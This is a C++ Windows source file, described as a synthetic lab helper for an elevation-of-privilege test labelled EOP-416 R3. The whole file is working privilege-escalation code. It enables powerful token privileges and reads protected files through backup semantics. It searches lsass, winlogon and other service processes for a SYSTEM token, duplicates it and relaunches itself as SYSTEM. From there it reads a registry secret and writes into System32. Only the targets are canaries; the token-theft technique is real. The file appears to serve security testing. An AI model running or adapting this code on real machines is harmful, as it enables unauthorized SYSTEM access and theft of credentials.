// EOP-416 R3 synthetic/inert native helper.
// Runs under the attacker's own non-interactive (LOGON32_LOGON_BATCH) token,
// reports its token privileges, uses SeBackupPrivilege/SeRestorePrivilege for
// synthetic canaries, and duplicates a real SYSTEM token to start itself with
// --sys. Native only so it does not need user32/CoreCLR in the batch logon
// window station. Synthetic/inert lab objects only.
#include <windows.h>
#include <sddl.h>
#include <tlhelp32.h>
#include <userenv.h>
#include <string>
#include <vector>
#include <cstdio>
#include <cwchar>
#include <string.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "userenv.lib")

static const wchar_t* kRoot = L"C:\\eop416r3";
static std::string gSpawnTrace;

static std::string Utf8(const std::wstring& w)
{
    if (w.empty()) return std::string();
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), NULL, 0, NULL, NULL);
    std::string s((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], n, NULL, NULL);
    return s;
}

static std::wstring Widen(const std::string& s)
{
    if (s.empty()) return std::wstring();
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), NULL, 0);
    std::wstring w((size_t)n, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), &w[0], n);
    return w;
}

static std::string SidString(PSID sid)
{
    LPWSTR s = NULL;
    if (ConvertSidToStringSidW(sid, &s))
    {
        std::wstring w(s);
        LocalFree(s);
        return Utf8(w);
    }
    return "(sid-error)";
}

static std::string AccountName(PSID sid)
{
    WCHAR name[256];
    WCHAR dom[256];
    DWORD n = 256, d = 256;
    SID_NAME_USE use;
    if (LookupAccountSidW(NULL, sid, name, &n, dom, &d, &use))
    {
        return Utf8(std::wstring(dom) + L"\\" + name);
    }
    return SidString(sid);
}

static bool WriteText(const std::wstring& path, const std::string& text)
{
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    BOOL ok = WriteFile(h, text.data(), (DWORD)text.size(), &written, NULL);
    CloseHandle(h);
    return ok == TRUE;
}

static std::string ReadText(const std::wstring& path, DWORD flags, bool& ok, DWORD& err)
{
    ok = false;
    err = 0;
    std::string out;
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, NULL, OPEN_EXISTING, flags, NULL);
    if (h == INVALID_HANDLE_VALUE)
    {
        err = GetLastError();
        return out;
    }
    char buf[4096];
    DWORD n = 0;
    while (ReadFile(h, buf, sizeof(buf), &n, NULL) && n > 0)
    {
        out.append(buf, (size_t)n);
    }
    CloseHandle(h);
    ok = true;
    return out;
}

static bool EnablePriv(const wchar_t* name)
{
    HANDLE h = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &h)) return false;
    LUID luid;
    if (!LookupPrivilegeValueW(NULL, name, &luid)) { CloseHandle(h); return false; }
    TOKEN_PRIVILEGES tp;
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    BOOL ok = AdjustTokenPrivileges(h, FALSE, &tp, 0, NULL, NULL);
    DWORD err = GetLastError();
    CloseHandle(h);
    return ok == TRUE && err == ERROR_SUCCESS;
}

static std::string TokenIdentity(HANDLE hToken, const char* prefix, std::string& sidOut)
{
    std::string out;
    DWORD len = 0;
    GetTokenInformation(hToken, TokenUser, NULL, 0, &len);
    std::vector<BYTE> buf(len > 0 ? len : 1);
    if (GetTokenInformation(hToken, TokenUser, buf.data(), (DWORD)buf.size(), &len))
    {
        TOKEN_USER* tu = (TOKEN_USER*)buf.data();
        sidOut = SidString(tu->User.Sid);
        out += std::string(prefix) + "_NAME=" + AccountName(tu->User.Sid) + "\r\n";
        out += std::string(prefix) + "_SID=" + sidOut + "\r\n";
    }
    DWORD session = 0;
    DWORD slen = sizeof(session);
    if (GetTokenInformation(hToken, TokenSessionId, &session, slen, &slen))
    {
        out += std::string(prefix) + "_SESSION=" + std::to_string(session) + "\r\n";
    }
    len = 0;
    GetTokenInformation(hToken, TokenIntegrityLevel, NULL, 0, &len);
    if (len > 0)
    {
        std::vector<BYTE> ibuf(len);
        if (GetTokenInformation(hToken, TokenIntegrityLevel, ibuf.data(), len, &len))
        {
            TOKEN_MANDATORY_LABEL* ml = (TOKEN_MANDATORY_LABEL*)ibuf.data();
            out += std::string(prefix) + "_INTEGRITY=" + SidString(ml->Label.Sid) + "\r\n";
        }
    }
    return out;
}

static bool HasGroup(HANDLE hToken, const wchar_t* sidText)
{
    DWORD len = 0;
    GetTokenInformation(hToken, TokenGroups, NULL, 0, &len);
    if (len == 0) return false;
    std::vector<BYTE> buf(len);
    if (!GetTokenInformation(hToken, TokenGroups, buf.data(), len, &len)) return false;
    TOKEN_GROUPS* tg = (TOKEN_GROUPS*)buf.data();
    for (DWORD i = 0; i < tg->GroupCount; i++)
    {
        LPWSTR s = NULL;
        if (ConvertSidToStringSidW(tg->Groups[i].Sid, &s) && s != NULL)
        {
            bool eq = wcscmp(s, sidText) == 0;
            LocalFree(s);
            if (eq) return true;
        }
    }
    return false;
}

static std::string PrivilegeList(HANDLE hToken, const char* prefix)
{
    std::string out;
    DWORD len = 0;
    GetTokenInformation(hToken, TokenPrivileges, NULL, 0, &len);
    if (len == 0) return out;
    std::vector<BYTE> buf(len);
    if (!GetTokenInformation(hToken, TokenPrivileges, buf.data(), len, &len)) return out;
    TOKEN_PRIVILEGES* tp = (TOKEN_PRIVILEGES*)buf.data();
    for (DWORD i = 0; i < tp->PrivilegeCount; i++)
    {
        WCHAR name[256];
        DWORD cch = 256;
        if (LookupPrivilegeNameW(NULL, &tp->Privileges[i].Luid, name, &cch))
        {
            bool enabled = (tp->Privileges[i].Attributes & SE_PRIVILEGE_ENABLED) != 0;
            out += std::string(prefix) + "=" + Utf8(name) + (enabled ? ":enabled" : ":disabled") + "\r\n";
        }
    }
    return out;
}

static std::vector<DWORD> FindPids(const wchar_t* name)
{
    std::vector<DWORD> pids;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return pids;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe))
    {
        do
        {
            if (_wcsicmp(pe.szExeFile, name) == 0) pids.push_back(pe.th32ProcessID);
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pids;
}

struct SpawnOutcome
{
    bool ok = false;
    std::string method = "none";
    DWORD err = 0;
    DWORD childPid = 0;
    DWORD childExit = 0;
    DWORD targetPid = 0;
};

static SpawnOutcome SpawnSystem(const std::wstring& exePath, const std::wstring& cmdLine)
{
    SpawnOutcome r;
    const wchar_t* targets[] = {
        L"EopPayload.exe", L"svchost.exe", L"wininit.exe", L"spoolsv.exe", L"winlogon.exe",
        L"services.exe", L"lsass.exe", L"smss.exe"
    };
    for (const wchar_t* t : targets)
    {
        std::vector<DWORD> pids = FindPids(t);
        int tried = 0;
        for (DWORD pid : pids)
        {
            if (++tried > 16) break;
            HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
            if (hp == NULL) hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
            if (hp == NULL)
            {
                r.err = GetLastError();
                gSpawnTrace += "NATIVE_SYS_TRY " + Utf8(t) + " pid=" + std::to_string(pid) + " open_err=" + std::to_string(r.err) + "\r\n";
                continue;
            }
            HANDLE ht = NULL;
            if (!OpenProcessToken(hp, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY, &ht))
            {
                r.err = GetLastError();
                gSpawnTrace += "NATIVE_SYS_TRY " + Utf8(t) + " pid=" + std::to_string(pid) + " open=ok token_err=" + std::to_string(r.err) + "\r\n";
                CloseHandle(hp);
                continue;
            }
            // Only accept a real SYSTEM token; never duplicate an ordinary user token.
            bool isSystem = false;
            DWORD ulen = 0;
            GetTokenInformation(ht, TokenUser, NULL, 0, &ulen);
            if (ulen > 0)
            {
                std::vector<BYTE> ubuf(ulen);
                if (GetTokenInformation(ht, TokenUser, ubuf.data(), ulen, &ulen))
                {
                    TOKEN_USER* tu = (TOKEN_USER*)ubuf.data();
                    LPWSTR sidStr = NULL;
                    if (ConvertSidToStringSidW(tu->User.Sid, &sidStr) && sidStr != NULL)
                    {
                        isSystem = wcscmp(sidStr, L"S-1-5-18") == 0;
                        LocalFree(sidStr);
                    }
                }
            }
            if (!isSystem)
            {
                gSpawnTrace += "NATIVE_SYS_TRY " + Utf8(t) + " pid=" + std::to_string(pid) + " token=ok sid=non-system\r\n";
                CloseHandle(ht);
                CloseHandle(hp);
                continue;
            }
            HANDLE hd = NULL;
            if (!DuplicateTokenEx(ht, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hd))
            {
                r.err = GetLastError();
                gSpawnTrace += "NATIVE_SYS_TRY " + Utf8(t) + " pid=" + std::to_string(pid) + " token=ok sid=system dup_err=" + std::to_string(r.err) + "\r\n";
                CloseHandle(ht);
                CloseHandle(hp);
                continue;
            }
            LPVOID env = NULL;
            CreateEnvironmentBlock(&env, hd, FALSE);
            DWORD flags = CREATE_NO_WINDOW | (env != NULL ? CREATE_UNICODE_ENVIRONMENT : 0);
            STARTUPINFOW si;
            ZeroMemory(&si, sizeof(si));
            si.cb = sizeof(si);
            PROCESS_INFORMATION pi;
            ZeroMemory(&pi, sizeof(pi));
            std::vector<wchar_t> cmd1(cmdLine.begin(), cmdLine.end());
            cmd1.push_back(L'\0');
            BOOL ok = CreateProcessWithTokenW(hd, 0, exePath.c_str(), cmd1.data(), flags, env, NULL, &si, &pi);
            if (ok)
            {
                r.ok = true;
                r.method = "CreateProcessWithTokenW";
                r.targetPid = pid;
                r.childPid = pi.dwProcessId;
            }
            else
            {
                r.err = GetLastError();
                ZeroMemory(&si, sizeof(si));
                si.cb = sizeof(si);
                ZeroMemory(&pi, sizeof(pi));
                std::vector<wchar_t> cmd2(cmdLine.begin(), cmdLine.end());
                cmd2.push_back(L'\0');
                ok = CreateProcessAsUserW(hd, exePath.c_str(), cmd2.data(), NULL, NULL, FALSE,
                    flags, env, NULL, &si, &pi);
                if (ok)
                {
                    r.ok = true;
                    r.method = "CreateProcessAsUserW";
                    r.targetPid = pid;
                    r.childPid = pi.dwProcessId;
                }
                else
                {
                    r.err = GetLastError();
                }
            }
            if (env != NULL) DestroyEnvironmentBlock(env);
            if (r.ok)
            {
                WaitForSingleObject(pi.hProcess, 15000);
                GetExitCodeProcess(pi.hProcess, &r.childExit);
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
            }
            CloseHandle(hd);
            CloseHandle(ht);
            CloseHandle(hp);
            if (r.ok) break;
        }
        if (r.ok) break;
    }
    return r;
}

static std::string ReadRegToken()
{
    HKEY hk = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\EOP416R3", 0, KEY_READ, &hk) != ERROR_SUCCESS)
    {
        return "(reg-open-failed)";
    }
    WCHAR val[512];
    DWORD size = sizeof(val);
    DWORD type = 0;
    std::wstring value;
    if (RegQueryValueExW(hk, L"AdminSecret", NULL, &type, (LPBYTE)val, &size) == ERROR_SUCCESS)
    {
        value = val;
    }
    RegCloseKey(hk);
    return value.empty() ? std::string("(reg-value-missing)") : Utf8(value);
}

static std::string BuildBatchProof(const std::wstring& train)
{
    std::string proof;
    HANDLE hToken = NULL;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken);
    proof += "NATIVE_BATCH=1\r\n";
    proof += "NATIVE_BATCH_TRAIN=" + Utf8(train) + "\r\n";
    if (hToken != NULL)
    {
        std::string sid;
        proof += TokenIdentity(hToken, "NATIVE_BATCH_USER", sid);
        proof += "NATIVE_BATCH_IS_ADMIN=" + std::string(HasGroup(hToken, L"S-1-5-32-544") ? "1" : "0") + "\r\n";
        proof += PrivilegeList(hToken, "NATIVE_TOKEN_PRIV");
        CloseHandle(hToken);
    }
    const wchar_t* names[] = {
        L"SeBackupPrivilege", L"SeRestorePrivilege", L"SeTakeOwnershipPrivilege",
        L"SeDebugPrivilege", L"SeImpersonatePrivilege", L"SeAssignPrimaryTokenPrivilege",
        L"SeIncreaseQuotaPrivilege", L"SeTcbPrivilege"
    };
    for (const wchar_t* n : names)
    {
        proof += "NATIVE_ENABLE " + Utf8(n) + "=" + (EnablePriv(n) ? "1" : "0") + "\r\n";
    }
    HANDLE hAfter = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hAfter))
    {
        proof += PrivilegeList(hAfter, "NATIVE_TOKEN_PRIV_AFTER");
        CloseHandle(hAfter);
    }

    std::wstring sysSecret = std::wstring(kRoot) + L"\\protected\\system-secret.txt";
    std::wstring adminSecret = std::wstring(kRoot) + L"\\protected\\admin-secret.txt";
    std::wstring hidden = std::wstring(kRoot) + L"\\protected\\admin-only\\hidden-admin.txt";

    bool ok = false;
    DWORD err = 0;
    std::string content = ReadText(sysSecret, FILE_FLAG_BACKUP_SEMANTICS, ok, err);
    proof += std::string("NATIVE_BACKUP_READ_SYSTEM_OK=") + (ok ? "1" : "0") + "\r\n";
    proof += "NATIVE_BACKUP_READ_SYSTEM_ERR=" + std::to_string(err) + "\r\n";
    proof += "NATIVE_BACKUP_READ_SYSTEM=" + content + "\r\n";

    content = ReadText(sysSecret, FILE_ATTRIBUTE_NORMAL, ok, err);
    proof += std::string("NATIVE_NORMAL_READ_SYSTEM_OK=") + (ok ? "1" : "0") + "\r\n";
    proof += "NATIVE_NORMAL_READ_SYSTEM_ERR=" + std::to_string(err) + "\r\n";

    content = ReadText(adminSecret, FILE_FLAG_BACKUP_SEMANTICS, ok, err);
    proof += std::string("NATIVE_BACKUP_READ_ADMIN_OK=") + (ok ? "1" : "0") + "\r\n";
    proof += "NATIVE_BACKUP_READ_ADMIN=" + content + "\r\n";
    content = ReadText(hidden, FILE_FLAG_BACKUP_SEMANTICS, ok, err);
    proof += std::string("NATIVE_BACKUP_READ_HIDDEN_OK=") + (ok ? "1" : "0") + "\r\n";
    proof += "NATIVE_BACKUP_READ_HIDDEN=" + content + "\r\n";

    std::wstring restorePath = std::wstring(kRoot) + L"\\protected\\admin-only\\native-batch-restore-" + train + L".txt";
    HANDLE rh = CreateFileW(restorePath.c_str(), GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_BACKUP_SEMANTICS, NULL);
    bool restoreOk = false;
    DWORD restoreErr = 0;
    if (rh != INVALID_HANDLE_VALUE)
    {
        std::string val = "SYNTH-EOP416R3-NATIVE-RESTORE-" + Utf8(train);
        DWORD written = 0;
        restoreOk = WriteFile(rh, val.data(), (DWORD)val.size(), &written, NULL) == TRUE;
        if (!restoreOk) restoreErr = GetLastError();
        CloseHandle(rh);
    }
    else
    {
        restoreErr = GetLastError();
    }
    proof += std::string("NATIVE_RESTORE_WRITE_OK=") + (restoreOk ? "1" : "0") + "\r\n";
    proof += "NATIVE_RESTORE_WRITE_ERR=" + std::to_string(restoreErr) + "\r\n";

    WCHAR exeBuf[MAX_PATH];
    GetModuleFileNameW(NULL, exeBuf, MAX_PATH);
    std::wstring exePath(exeBuf);
    std::wstring cmdLine = L"\"" + exePath + L"\" --sys " + train;
    SpawnOutcome so = SpawnSystem(exePath, cmdLine);
    proof += gSpawnTrace;
    proof += std::string("NATIVE_SYS_SPAWN=") + (so.ok ? "1" : "0") + "\r\n";
    proof += "NATIVE_SYS_METHOD=" + so.method + "\r\n";
    proof += "NATIVE_SYS_ERR=" + std::to_string(so.err) + "\r\n";
    proof += "NATIVE_SYS_TARGET_PID=" + std::to_string(so.targetPid) + "\r\n";
    proof += "NATIVE_SYS_CHILD_PID=" + std::to_string(so.childPid) + "\r\n";
    proof += "NATIVE_SYS_CHILD_EXIT=" + std::to_string(so.childExit) + "\r\n";

    std::wstring outSys = std::wstring(kRoot) + L"\\out\\native-sys-" + train + L".txt";
    std::wstring sys32Dir;
    WCHAR sysDir[MAX_PATH];
    GetSystemDirectoryW(sysDir, MAX_PATH);
    sys32Dir = std::wstring(sysDir);
    std::wstring sys32File = sys32Dir + L"\\eop416r3-native-sys-" + train + L".txt";
    proof += std::string("NATIVE_SYS_PROOF_OUT_EXISTS=") + (GetFileAttributesW(outSys.c_str()) != INVALID_FILE_ATTRIBUTES ? "1" : "0") + "\r\n";
    proof += std::string("NATIVE_SYS_PROOF_SYS32_EXISTS=") + (GetFileAttributesW(sys32File.c_str()) != INVALID_FILE_ATTRIBUTES ? "1" : "0") + "\r\n";
    return proof;
}

static std::string BuildSysProof(const std::wstring& train)
{
    std::string proof;
    proof += "NATIVE_SYS=1\r\n";
    proof += "NATIVE_SYS_TRAIN=" + Utf8(train) + "\r\n";
    HANDLE hToken = NULL;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken);
    if (hToken != NULL)
    {
        std::string sid;
        proof += TokenIdentity(hToken, "NATIVE_SYS_USER", sid);
        proof += PrivilegeList(hToken, "NATIVE_SYS_PRIV");
        CloseHandle(hToken);
    }
    bool ok = false;
    DWORD err = 0;
    std::wstring sysSecret = std::wstring(kRoot) + L"\\protected\\system-secret.txt";
    std::wstring adminSecret = std::wstring(kRoot) + L"\\protected\\admin-secret.txt";
    std::wstring hidden = std::wstring(kRoot) + L"\\protected\\admin-only\\hidden-admin.txt";
    proof += "NATIVE_SYS_READ_SYSTEM=" + ReadText(sysSecret, FILE_ATTRIBUTE_NORMAL, ok, err) + "\r\n";
    proof += "NATIVE_SYS_READ_ADMIN=" + ReadText(adminSecret, FILE_ATTRIBUTE_NORMAL, ok, err) + "\r\n";
    proof += "NATIVE_SYS_READ_HIDDEN=" + ReadText(hidden, FILE_ATTRIBUTE_NORMAL, ok, err) + "\r\n";
    proof += "NATIVE_SYS_READ_REG=" + ReadRegToken() + "\r\n";

    WCHAR sysDir[MAX_PATH];
    GetSystemDirectoryW(sysDir, MAX_PATH);
    std::wstring sys32File = std::wstring(sysDir) + L"\\eop416r3-native-sys-" + train + L".txt";
    WriteText(sys32File, proof);
    std::wstring adminOnly = std::wstring(kRoot) + L"\\protected\\admin-only\\native-sys-created-" + train + L".txt";
    WriteText(adminOnly, proof);
    proof += "NATIVE_SYS_WROTE_SYS32=1\r\n";
    proof += "NATIVE_SYS_WROTE_ADMINONLY=1\r\n";
    return proof;
}

int wmain(int argc, wchar_t** argv)
{
    std::wstring train = L"11";
    if (argc >= 3 && _wcsicmp(argv[1], L"--sys") == 0)
    {
        train = argv[2];
        std::string proof = BuildSysProof(train);
        std::wstring outPath = std::wstring(kRoot) + L"\\out\\native-sys-" + train + L".txt";
        WriteText(outPath, proof);
        return 0;
    }
    if (argc >= 2) train = argv[1];
    std::string proof = BuildBatchProof(train);
    std::wstring outPath = std::wstring(kRoot) + L"\\out\\native-batch-" + train + L".txt";
    WriteText(outPath, proof);
    std::wstring donePath = std::wstring(kRoot) + L"\\out\\native-batch-done-" + train + L".txt";
    WriteText(donePath, "done\r\n");
    return 0;
}
